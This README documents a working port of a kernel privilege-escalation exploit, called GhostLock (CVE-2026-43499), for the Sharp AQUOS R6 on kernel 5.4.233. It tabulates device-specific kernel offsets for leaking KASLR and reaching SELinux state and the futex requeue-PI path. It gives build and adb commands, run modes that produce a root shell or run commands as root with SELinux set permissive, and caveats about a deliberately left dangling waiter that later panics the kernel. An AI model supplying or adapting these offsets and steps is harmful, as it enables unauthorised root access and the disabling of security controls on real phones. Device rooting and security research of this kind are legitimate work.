# Sharp AQUOS R6 (A101SH / SGA101SH / Judau) — kernel 5.4.233-qgki

Working GhostLock (CVE-2026-43499) port for the AQUOS R6 on build 03.00.09
(kernel `5.4.233-qgki #5 SMP PREEMPT Wed Oct 16 09:28:16 JST 2024`, clang 11.0.2
r383902b, SM8350/lahaina, 39-bit VA, KASLR on, SELinux enforcing).

Verified on device: W1 SELinux permissive, W2 uid=0, then a root script via
`--exec`. This does **not** use the LSPrivilege profile pipeline (there is no
5.4 profile yet), it is the standalone `ghostlock54` implementation with this
device's offsets baked in.

## Offsets (relative to `_text`, runtime `_text` leaked by perf min-IP)

Build reference: Sharp `AQUOS_R6_030000` (5.4.147) kernel + this device's
`/proc/config.gz` + clang r383902b; anchors verified on device with perf
callchain / register sampling (`build_5.4.147/ANCHORS.md` in the research tree).

| macro | offset | how measured on device |
|---|---|---|
| `LINK_TEXT` | `0xffffffc010080000` | `_text` without KASLR |
| `OFF_SELINUX_STATE` | `0x28b5000` | `x8` at `sel_read_enforce+0x54/0x58` = `0xffffffe430135000` |
| `OFF_SEL_READ_ENFORCE` | `0x698a34` | perf IP window (5 loads aligned with build disasm) |
| `OFF_FUTEX_WAIT_REQUEUE_PI` | `0x31dfc4` | `__arm64_sys_futex(0x31e56c) - 0x5a8`; `sp+0x230 == __arm64_sys_futex` entry SP |
| `OFF_TASK_STATE` | `0x52d508` | callchain chain: proc_task_name 0x52cb90 / proc_pid_status 0x52cd64 / task_state 0x52d508 (adjacency byte-exact) |
| `OFF_INIT_TASK` | `0x272dac0` | estimate (print only) |
| `OFF_LOG_BUF` | `0x287cfac` | estimate, only to build `k_write_value = (x+0xffff)&~0xffff` |
| `OFF_GET_TASK_PID` | unused | |

Other anchors measured on the same boot (build 5.4.147 → device 5.4.233):
`el0_svc` 0x4f00, `el0_svc_handler` 0x22fd8c, `el0_svc_common` 0x22fe0c,
`__arm64_sys_getpid` 0x267f7c, `__arm64_sys_getuid` 0x268018, `do_futex` 0x31ac98,
`__arm64_sys_futex` 0x31e56c, `seq_read` 0x4b4288, `proc_single_show` 0x526e8c,
`__vfs_read` 0x47e050, `vfs_read` 0x47e314, `ksys_read` 0x47ea68,
`__arm64_sys_read` 0x47eb4c. Drift from 5.4.147 grows roughly linearly
(+0x4880 at 0x22b58c → +0xB100 at 0x68d934), residuals ≈ ±1 KB.

## Build

```sh
NDK=~/Library/Android/sdk/ndk/28.2.13676358
$NDK/toolchains/llvm/prebuilt/darwin-x86_64/bin/aarch64-linux-android30-clang \
    -static -O2 -o ghostlock54 ghostlock54.c
adb push ghostlock54 /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/ghostlock54
```

## Run

```sh
# leak only (perf leaks: text, selinux_state, current task/cred)
adb shell /data/local/tmp/ghostlock54 --leak-only
adb shell /data/local/tmp/ghostlock54 --leak-y-only

# full run, interactive root shell (needs a tty for sh -i)
adb shell /data/local/tmp/ghostlock54

# full run, execute one command as root
adb shell /data/local/tmp/ghostlock54 --exec '/data/local/tmp/cap.sh'
```

`--post-root <cmd>` is the internal re-exec entry (do not call directly).

## Known behavior / caveats

- After a successful run the kernel can panic and reboot a while later (a
  dangling PI waiter is left behind by design). It does not affect getting
  root: the W1/W2 writes and the post-root exec happen before any crash.
  Reboot restores SELinux enforcing.
- Adding an extra (5th) `write_value()` call to set `cred->cap_bset` caused
  repeated panics in testing; the shipped 4-write sequence is the stable one.
- `kptr_restrict=2` on this kernel: `/proc/kallsyms` shows zero addresses even
  as uid 0 (needs `CAP_SYS_ADMIN` to change the sysctl; bounding set is
  0x8000c0 = CAP_SETGID|CAP_SETUID only).
- All offsets are `_text`-relative; KASLR is re-leaked on every run.
